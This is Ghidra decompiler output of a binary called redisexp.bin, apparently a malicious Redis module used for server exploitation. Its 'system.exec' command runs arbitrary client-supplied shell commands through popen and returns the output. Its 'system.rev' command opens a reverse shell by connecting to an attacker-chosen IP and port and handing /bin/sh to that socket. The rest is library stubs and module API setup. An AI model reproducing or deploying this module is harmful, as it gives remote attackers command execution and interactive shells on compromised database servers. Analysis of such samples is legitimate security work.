/*
 * Decompilato con Ghidra 11.4.3
 * Programma: redisexp.bin
 * Architettura: x86:LE:64:default
 * Filtro funzioni: .*
 */

// ---- FUN_00102780 @ 00102780 ----

void FUN_00102780(void)

{
  (*(code *)PTR_00305010)();
  return;
}

// ---- strlen @ 00102790 ----
size_t strlen(char *__s)

{
  size_t sVar1;
  
  sVar1 = (*(code *)PTR_strlen_00305018)();
  return sVar1;
}

// ---- __stack_chk_fail @ 001027a0 ----

void __stack_chk_fail(void)

{
  (*(code *)PTR___stack_chk_fail_00305020)();
  return;
}

// ---- htons @ 001027b0 ----
uint16_t htons(uint16_t __hostshort)

{
  uint16_t uVar1;
  
  uVar1 = (*(code *)PTR_htons_00305028)();
  return uVar1;
}

// ---- dup2 @ 001027c0 ----
int dup2(int __fd,int __fd2)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_dup2_00305030)();
  return iVar1;
}

// ---- pclose @ 001027d0 ----
int pclose(FILE *__stream)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_pclose_00305038)();
  return iVar1;
}

// ---- fgets @ 001027e0 ----
char * fgets(char *__s,int __n,FILE *__stream)

{
  char *pcVar1;
  
  pcVar1 = (char *)(*(code *)PTR_fgets_00305040)();
  return pcVar1;
}

// ---- execve @ 001027f0 ----
int execve(char *__path,char **__argv,char **__envp)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_execve_00305048)();
  return iVar1;
}

// ---- inet_addr @ 00102800 ----
in_addr_t inet_addr(char *__cp)

{
  in_addr_t iVar1;
  
  iVar1 = (*(code *)PTR_inet_addr_00305050)();
  return iVar1;
}

// ---- malloc @ 00102810 ----
void * malloc(size_t __size)

{
  void *pvVar1;
  
  pvVar1 = (void *)(*(code *)PTR_malloc_00305058)();
  return pvVar1;
}

// ---- realloc @ 00102820 ----
void * realloc(void *__ptr,size_t __size)

{
  void *pvVar1;
  
  pvVar1 = (void *)(*(code *)PTR_realloc_00305060)();
  return pvVar1;
}

// ---- popen @ 00102830 ----
FILE * popen(char *__command,char *__modes)

{
  FILE *pFVar1;
  
  pFVar1 = (FILE *)(*(code *)PTR_popen_00305068)();
  return pFVar1;
}

// ---- atoi @ 00102840 ----
int atoi(char *__nptr)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_atoi_00305070)();
  return iVar1;
}

// ---- strcat @ 00102850 ----
char * strcat(char *__dest,char *__src)

{
  char *pcVar1;
  
  pcVar1 = (char *)(*(code *)PTR_strcat_00305078)();
  return pcVar1;
}

// ---- connect @ 00102860 ----
int connect(int __fd,sockaddr *__addr,socklen_t __len)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_connect_00305080)();
  return iVar1;
}

// ---- socket @ 00102870 ----
int socket(int __domain,int __type,int __protocol)

{
  int iVar1;
  
  iVar1 = (*_DAT_00305088)();
  return iVar1;
}

// ---- RedisModule_Init @ 00102880 ----

int processEntry RedisModule_Init(RedisModuleCtx *ctx,char *name,int ver,int apiver)

{
  int iVar1;
  int in_ECX;
  char *in_RSI;
  RedisModuleCtx *in_RDI;
  int apiver_local;
  int ver_local;
  char *name_local;
  RedisModuleCtx *ctx_local;
  void *getapifuncptr;
  
  RedisModule_GetApi = *(_func_int_char_ptr_void_ptr **)in_RDI;
  (*RedisModule_GetApi)("RedisModule_Alloc",&RedisModule_Alloc);
  (*RedisModule_GetApi)("RedisModule_Calloc",&RedisModule_Calloc);
  (*RedisModule_GetApi)("RedisModule_Free",&RedisModule_Free);
  (*RedisModule_GetApi)("RedisModule_Realloc",&RedisModule_Realloc);
  (*RedisModule_GetApi)("RedisModule_Strdup",&RedisModule_Strdup);
  (*RedisModule_GetApi)("RedisModule_CreateCommand",&RedisModule_CreateCommand);
  (*RedisModule_GetApi)("RedisModule_SetModuleAttribs",&RedisModule_SetModuleAttribs);
  (*RedisModule_GetApi)("RedisModule_IsModuleNameBusy",&RedisModule_IsModuleNameBusy);
  (*RedisModule_GetApi)("RedisModule_WrongArity",&RedisModule_WrongArity);
  (*RedisModule_GetApi)("RedisModule_ReplyWithLongLong",&RedisModule_ReplyWithLongLong);
  (*RedisModule_GetApi)("RedisModule_ReplyWithError",&RedisModule_ReplyWithError);
  (*RedisModule_GetApi)("RedisModule_ReplyWithSimpleString",&RedisModule_ReplyWithSimpleString);
  (*RedisModule_GetApi)("RedisModule_ReplyWithArray",&RedisModule_ReplyWithArray);
  (*RedisModule_GetApi)("RedisModule_ReplySetArrayLength",&RedisModule_ReplySetArrayLength);
  (*RedisModule_GetApi)("RedisModule_ReplyWithStringBuffer",&RedisModule_ReplyWithStringBuffer);
  (*RedisModule_GetApi)("RedisModule_ReplyWithString",&RedisModule_ReplyWithString);
  (*RedisModule_GetApi)("RedisModule_ReplyWithNull",&RedisModule_ReplyWithNull);
  (*RedisModule_GetApi)("RedisModule_ReplyWithCallReply",&RedisModule_ReplyWithCallReply);
  (*RedisModule_GetApi)("RedisModule_ReplyWithDouble",&RedisModule_ReplyWithDouble);
  (*RedisModule_GetApi)("RedisModule_ReplySetArrayLength",&RedisModule_ReplySetArrayLength);
  (*RedisModule_GetApi)("RedisModule_GetSelectedDb",&RedisModule_GetSelectedDb);
  (*RedisModule_GetApi)("RedisModule_SelectDb",&RedisModule_SelectDb);
  (*RedisModule_GetApi)("RedisModule_OpenKey",&RedisModule_OpenKey);
  (*RedisModule_GetApi)("RedisModule_CloseKey",&RedisModule_CloseKey);
  (*RedisModule_GetApi)("RedisModule_KeyType",&RedisModule_KeyType);
  (*RedisModule_GetApi)("RedisModule_ValueLength",&RedisModule_ValueLength);
  (*RedisModule_GetApi)("RedisModule_ListPush",&RedisModule_ListPush);
  (*RedisModule_GetApi)("RedisModule_ListPop",&RedisModule_ListPop);
  (*RedisModule_GetApi)("RedisModule_StringToLongLong",&RedisModule_StringToLongLong);
  (*RedisModule_GetApi)("RedisModule_StringToDouble",&RedisModule_StringToDouble);
  (*RedisModule_GetApi)("RedisModule_Call",&RedisModule_Call);
  (*RedisModule_GetApi)("RedisModule_CallReplyProto",&RedisModule_CallReplyProto);
  (*RedisModule_GetApi)("RedisModule_FreeCallReply",&RedisModule_FreeCallReply);
  (*RedisModule_GetApi)("RedisModule_CallReplyInteger",&RedisModule_CallReplyInteger);
  (*RedisModule_GetApi)("RedisModule_CallReplyType",&RedisModule_CallReplyType);
  (*RedisModule_GetApi)("RedisModule_CallReplyLength",&RedisModule_CallReplyLength);
  (*RedisModule_GetApi)("RedisModule_CallReplyArrayElement",&RedisModule_CallReplyArrayElement);
  (*RedisModule_GetApi)("RedisModule_CallReplyStringPtr",&RedisModule_CallReplyStringPtr);
  (*RedisModule_GetApi)
            ("RedisModule_CreateStringFromCallReply",&RedisModule_CreateStringFromCallReply);
  (*RedisModule_GetApi)("RedisModule_CreateString",&RedisModule_CreateString);
  (*RedisModule_GetApi)
            ("RedisModule_CreateStringFromLongLong",&RedisModule_CreateStringFromLongLong);
  (*RedisModule_GetApi)("RedisModule_CreateStringFromString",&RedisModule_CreateStringFromString);
  (*RedisModule_GetApi)("RedisModule_CreateStringPrintf",&RedisModule_CreateStringPrintf);
  (*RedisModule_GetApi)("RedisModule_FreeString",&RedisModule_FreeString);
  (*RedisModule_GetApi)("RedisModule_StringPtrLen",&RedisModule_StringPtrLen);
  (*RedisModule_GetApi)("RedisModule_AutoMemory",&RedisModule_AutoMemory);
  (*RedisModule_GetApi)("RedisModule_Replicate",&RedisModule_Replicate);
  (*RedisModule_GetApi)("RedisModule_ReplicateVerbatim",&RedisModule_ReplicateVerbatim);
  (*RedisModule_GetApi)("RedisModule_DeleteKey",&RedisModule_DeleteKey);
  (*RedisModule_GetApi)("RedisModule_UnlinkKey",&RedisModule_UnlinkKey);
  (*RedisModule_GetApi)("RedisModule_StringSet",&RedisModule_StringSet);
  (*RedisModule_GetApi)("RedisModule_StringDMA",&RedisModule_StringDMA);
  (*RedisModule_GetApi)("RedisModule_StringTruncate",&RedisModule_StringTruncate);
  (*RedisModule_GetApi)("RedisModule_GetExpire",&RedisModule_GetExpire);
  (*RedisModule_GetApi)("RedisModule_SetExpire",&RedisModule_SetExpire);
  (*RedisModule_GetApi)("RedisModule_ZsetAdd",&RedisModule_ZsetAdd);
  (*RedisModule_GetApi)("RedisModule_ZsetIncrby",&RedisModule_ZsetIncrby);
  (*RedisModule_GetApi)("RedisModule_ZsetScore",&RedisModule_ZsetScore);
  (*RedisModule_GetApi)("RedisModule_ZsetRem",&RedisModule_ZsetRem);
  (*RedisModule_GetApi)("RedisModule_ZsetRangeStop",&RedisModule_ZsetRangeStop);
  (*RedisModule_GetApi)("RedisModule_ZsetFirstInScoreRange",&RedisModule_ZsetFirstInScoreRange);
  (*RedisModule_GetApi)("RedisModule_ZsetLastInScoreRange",&RedisModule_ZsetLastInScoreRange);
  (*RedisModule_GetApi)("RedisModule_ZsetFirstInLexRange",&RedisModule_ZsetFirstInLexRange);
  (*RedisModule_GetApi)("RedisModule_ZsetLastInLexRange",&RedisModule_ZsetLastInLexRange);
  (*RedisModule_GetApi)("RedisModule_ZsetRangeCurrentElement",&RedisModule_ZsetRangeCurrentElement);
  (*RedisModule_GetApi)("RedisModule_ZsetRangeNext",&RedisModule_ZsetRangeNext);
  (*RedisModule_GetApi)("RedisModule_ZsetRangePrev",&RedisModule_ZsetRangePrev);
  (*RedisModule_GetApi)("RedisModule_ZsetRangeEndReached",&RedisModule_ZsetRangeEndReached);
  (*RedisModule_GetApi)("RedisModule_HashSet",&RedisModule_HashSet);
  (*RedisModule_GetApi)("RedisModule_HashGet",&RedisModule_HashGet);
  (*RedisModule_GetApi)("RedisModule_IsKeysPositionRequest",&RedisModule_IsKeysPositionRequest);
  (*RedisModule_GetApi)("RedisModule_KeyAtPos",&RedisModule_KeyAtPos);
  (*RedisModule_GetApi)("RedisModule_GetClientId",&RedisModule_GetClientId);
  (*RedisModule_GetApi)("RedisModule_GetContextFlags",&RedisModule_GetContextFlags);
  (*RedisModule_GetApi)("RedisModule_PoolAlloc",&RedisModule_PoolAlloc);
  (*RedisModule_GetApi)("RedisModule_CreateDataType",&RedisModule_CreateDataType);
  (*RedisModule_GetApi)("RedisModule_ModuleTypeSetValue",&RedisModule_ModuleTypeSetValue);
  (*RedisModule_GetApi)("RedisModule_ModuleTypeGetType",&RedisModule_ModuleTypeGetType);
  (*RedisModule_GetApi)("RedisModule_ModuleTypeGetValue",&RedisModule_ModuleTypeGetValue);
  (*RedisModule_GetApi)("RedisModule_SaveUnsigned",&RedisModule_SaveUnsigned);
  (*RedisModule_GetApi)("RedisModule_LoadUnsigned",&RedisModule_LoadUnsigned);
  (*RedisModule_GetApi)("RedisModule_SaveSigned",&RedisModule_SaveSigned);
  (*RedisModule_GetApi)("RedisModule_LoadSigned",&RedisModule_LoadSigned);
  (*RedisModule_GetApi)("RedisModule_SaveString",&RedisModule_SaveString);
  (*RedisModule_GetApi)("RedisModule_SaveStringBuffer",&RedisModule_SaveStringBuffer);
  (*RedisModule_GetApi)("RedisModule_LoadString",&RedisModule_LoadString);
  (*RedisModule_GetApi)("RedisModule_LoadStringBuffer",&RedisModule_LoadStringBuffer);
  (*RedisModule_GetApi)("RedisModule_SaveDouble",&RedisModule_SaveDouble);
  (*RedisModule_GetApi)("RedisModule_LoadDouble",&RedisModule_LoadDouble);
  (*RedisModule_GetApi)("RedisModule_SaveFloat",&RedisModule_SaveFloat);
  (*RedisModule_GetApi)("RedisModule_LoadFloat",&RedisModule_LoadFloat);
  (*RedisModule_GetApi)("RedisModule_EmitAOF",&RedisModule_EmitAOF);
  (*RedisModule_GetApi)("RedisModule_Log",&RedisModule_Log);
  (*RedisModule_GetApi)("RedisModule_LogIOError",&RedisModule_LogIOError);
  (*RedisModule_GetApi)("RedisModule_StringAppendBuffer",&RedisModule_StringAppendBuffer);
  (*RedisModule_GetApi)("RedisModule_RetainString",&RedisModule_RetainString);
  (*RedisModule_GetApi)("RedisModule_StringCompare",&RedisModule_StringCompare);
  (*RedisModule_GetApi)("RedisModule_GetContextFromIO",&RedisModule_GetContextFromIO);
  (*RedisModule_GetApi)("RedisModule_Milliseconds",&RedisModule_Milliseconds);
  (*RedisModule_GetApi)("RedisModule_DigestAddStringBuffer",&RedisModule_DigestAddStringBuffer);
  (*RedisModule_GetApi)("RedisModule_DigestAddLongLong",&RedisModule_DigestAddLongLong);
  (*RedisModule_GetApi)("RedisModule_DigestEndSequence",&RedisModule_DigestEndSequence);
  (*RedisModule_GetApi)("RedisModule_CreateDict",&RedisModule_CreateDict);
  (*RedisModule_GetApi)("RedisModule_FreeDict",&RedisModule_FreeDict);
  (*RedisModule_GetApi)("RedisModule_DictSize",&RedisModule_DictSize);
  (*RedisModule_GetApi)("RedisModule_DictSetC",&RedisModule_DictSetC);
  (*RedisModule_GetApi)("RedisModule_DictReplaceC",&RedisModule_DictReplaceC);
  (*RedisModule_GetApi)("RedisModule_DictSet",&RedisModule_DictSet);
  (*RedisModule_GetApi)("RedisModule_DictReplace",&RedisModule_DictReplace);
  (*RedisModule_GetApi)("RedisModule_DictGetC",&RedisModule_DictGetC);
  (*RedisModule_GetApi)("RedisModule_DictGet",&RedisModule_DictGet);
  (*RedisModule_GetApi)("RedisModule_DictDelC",&RedisModule_DictDelC);
  (*RedisModule_GetApi)("RedisModule_DictDel",&RedisModule_DictDel);
  (*RedisModule_GetApi)("RedisModule_DictIteratorStartC",&RedisModule_DictIteratorStartC);
  (*RedisModule_GetApi)("RedisModule_DictIteratorStart",&RedisModule_DictIteratorStart);
  (*RedisModule_GetApi)("RedisModule_DictIteratorStop",&RedisModule_DictIteratorStop);
  (*RedisModule_GetApi)("RedisModule_DictIteratorReseekC",&RedisModule_DictIteratorReseekC);
  (*RedisModule_GetApi)("RedisModule_DictIteratorReseek",&RedisModule_DictIteratorReseek);
  (*RedisModule_GetApi)("RedisModule_DictNextC",&RedisModule_DictNextC);
  (*RedisModule_GetApi)("RedisModule_DictPrevC",&RedisModule_DictPrevC);
  (*RedisModule_GetApi)("RedisModule_DictNext",&RedisModule_DictNext);
  (*RedisModule_GetApi)("RedisModule_DictPrev",&RedisModule_DictPrev);
  (*RedisModule_GetApi)("RedisModule_DictCompare",&RedisModule_DictCompare);
  (*RedisModule_GetApi)("RedisModule_DictCompareC",&RedisModule_DictCompareC);
  if ((RedisModule_IsModuleNameBusy != (_func_int_char_ptr *)0x0) &&
     (iVar1 = (*RedisModule_IsModuleNameBusy)(in_RSI), iVar1 != 0)) {
    return 1;
  }
  (*RedisModule_SetModuleAttribs)(in_RDI,in_RSI,(int)ctx,in_ECX);
  return 0;
}

// ---- DoCommand @ 00103709 ----

int DoCommand(RedisModuleCtx *ctx,RedisModuleString **argv,int argc)

{
  _func_RedisModuleString_ptr_RedisModuleCtx_ptr_char_ptr_size_t *p_Var1;
  size_t sVar2;
  char *pcVar3;
  size_t sVar4;
  long in_FS_OFFSET;
  int argc_local;
  RedisModuleString **argv_local;
  RedisModuleCtx *ctx_local;
  size_t cmd_len;
  size_t size;
  char *output;
  char *cmd;
  FILE *fp;
  char *buf;
  RedisModuleString *ret;
  long local_20;
  
  local_20 = *(long *)(in_FS_OFFSET + 0x28);
  if (argc == 2) {
    size = 0x400;
    cmd = (*RedisModule_StringPtrLen)(argv[1],&cmd_len);
    fp = (FILE *)popen(cmd,"r");
    buf = (char *)malloc(size);
    output = (char *)malloc(size);
    while( true ) {
      pcVar3 = fgets(buf,8,(FILE *)fp);
      p_Var1 = RedisModule_CreateString;
      if (pcVar3 == (char *)0x0) break;
      sVar4 = strlen(buf);
      sVar2 = strlen(output);
      if (size <= sVar2 + sVar4) {
        output = (char *)realloc(output,size * 4);
        size = size << 1;
      }
      strcat(output,buf);
    }
    sVar4 = strlen(output);
    ret = (*p_Var1)(ctx,output,sVar4);
    (*RedisModule_ReplyWithString)(ctx,ret);
    pclose((FILE *)fp);
  }
  if (local_20 != *(long *)(in_FS_OFFSET + 0x28)) {
    __stack_chk_fail();
  }
  return 0;
}

// ---- RevShellCommand @ 00103883 ----

int RevShellCommand(RedisModuleCtx *ctx,RedisModuleString **argv,int argc)

{
  long lVar1;
  int iVar2;
  long in_FS_OFFSET;
  int argc_local;
  RedisModuleString **argv_local;
  RedisModuleCtx *ctx_local;
  int port;
  int s;
  size_t cmd_len;
  char *ip;
  char *port_s;
  sockaddr_in sa;
  
  lVar1 = *(long *)(in_FS_OFFSET + 0x28);
  if (argc == 3) {
    ip = (*RedisModule_StringPtrLen)(argv[1],&cmd_len);
    port_s = (*RedisModule_StringPtrLen)(argv[2],&cmd_len);
    iVar2 = atoi(port_s);
    sa.sin_family = 2;
    sa.sin_addr.s_addr = inet_addr(ip);
    sa.sin_port = htons((uint16_t)iVar2);
    iVar2 = socket(2,1,0);
    connect(iVar2,(sockaddr *)&sa,0x10);
    dup2(iVar2,0);
    dup2(iVar2,1);
    dup2(iVar2,2);
    execve("/bin/sh",(char **)0x0,(char **)0x0);
  }
  if (lVar1 != *(long *)(in_FS_OFFSET + 0x28)) {
    __stack_chk_fail();
  }
  return 0;
}

// ---- RedisModule_OnLoad @ 001039be ----

int RedisModule_OnLoad(RedisModuleCtx *ctx,RedisModuleString **argv,int argc)

{
  int iVar1;
  undefined1 *puVar2;
  int in_stack_ffffffffffffffd8;
  int in_stack_ffffffffffffffe0;
  int argc_local;
  RedisModuleString **argv_local;
  RedisModuleCtx *ctx_local;
  
  puVar2 = &stack0xfffffffffffffff8;
  iVar1 = RedisModule_Init((RedisModuleCtx *)0x1,(char *)0x1039ee,in_stack_ffffffffffffffd8,
                           in_stack_ffffffffffffffe0);
  if (iVar1 == 1) {
    iVar1 = 1;
  }
  else {
    iVar1 = (*RedisModule_CreateCommand)
                      (*(RedisModuleCtx **)(puVar2 + -8),"system.exec",DoCommand,"readonly",1,1,1);
    if (iVar1 == 1) {
      iVar1 = 1;
    }
    else {
      iVar1 = (*RedisModule_CreateCommand)
                        (*(RedisModuleCtx **)(puVar2 + -8),"system.rev",RevShellCommand,"readonly",1
                         ,1,1);
      if (iVar1 == 1) {
        iVar1 = 1;
      }
      else {
        iVar1 = 0;
      }
    }
  }
  return iVar1;
}

// ---- strlen @ 00306000 ----
size_t strlen(char *__s)

{
                    /* strlen@@GLIBC_2.2.5 */
  halt_baddata();
}

// ---- __stack_chk_fail @ 00306008 ----
void __stack_chk_fail(void)

{
                    /* __stack_chk_fail@@GLIBC_2.4 */
  halt_baddata();
}

// ---- htons @ 00306010 ----
uint16_t htons(uint16_t __hostshort)

{
                    /* htons@@GLIBC_2.2.5 */
  halt_baddata();
}

// ---- dup2 @ 00306018 ----
int dup2(int __fd,int __fd2)

{
                    /* dup2@@GLIBC_2.2.5 */
  halt_baddata();
}

// ---- pclose @ 00306020 ----
int pclose(FILE *__stream)

{
                    /* pclose@@GLIBC_2.2.5 */
  halt_baddata();
}

// ---- fgets @ 00306028 ----
char * fgets(char *__s,int __n,FILE *__stream)

{
                    /* fgets@@GLIBC_2.2.5 */
  halt_baddata();
}

// ---- execve @ 00306030 ----
int execve(char *__path,char **__argv,char **__envp)

{
                    /* execve@@GLIBC_2.2.5 */
  halt_baddata();
}

// ---- inet_addr @ 00306038 ----
in_addr_t inet_addr(char *__cp)

{
                    /* inet_addr@@GLIBC_2.2.5 */
  halt_baddata();
}

// ---- malloc @ 00306040 ----
void * malloc(size_t __size)

{
                    /* malloc@@GLIBC_2.2.5 */
  halt_baddata();
}

// ---- realloc @ 00306048 ----
void * realloc(void *__ptr,size_t __size)

{
                    /* realloc@@GLIBC_2.2.5 */
  halt_baddata();
}

// ---- popen @ 00306050 ----
FILE * popen(char *__command,char *__modes)

{
                    /* popen@@GLIBC_2.2.5 */
  halt_baddata();
}

// ---- atoi @ 00306058 ----
int atoi(char *__nptr)

{
                    /* atoi@@GLIBC_2.2.5 */
  halt_baddata();
}

// ---- strcat @ 00306060 ----
char * strcat(char *__dest,char *__src)

{
                    /* strcat@@GLIBC_2.2.5 */
  halt_baddata();
}

// ---- connect @ 00306068 ----
int connect(int __fd,sockaddr *__addr,socklen_t __len)

{
                    /* connect@@GLIBC_2.2.5 */
  halt_baddata();
}

// ---- socket @ 00306070 ----
int socket(int __domain,int __type,int __protocol)

{
                    /* socket@@GLIBC_2.2.5 */
  halt_baddata();
}
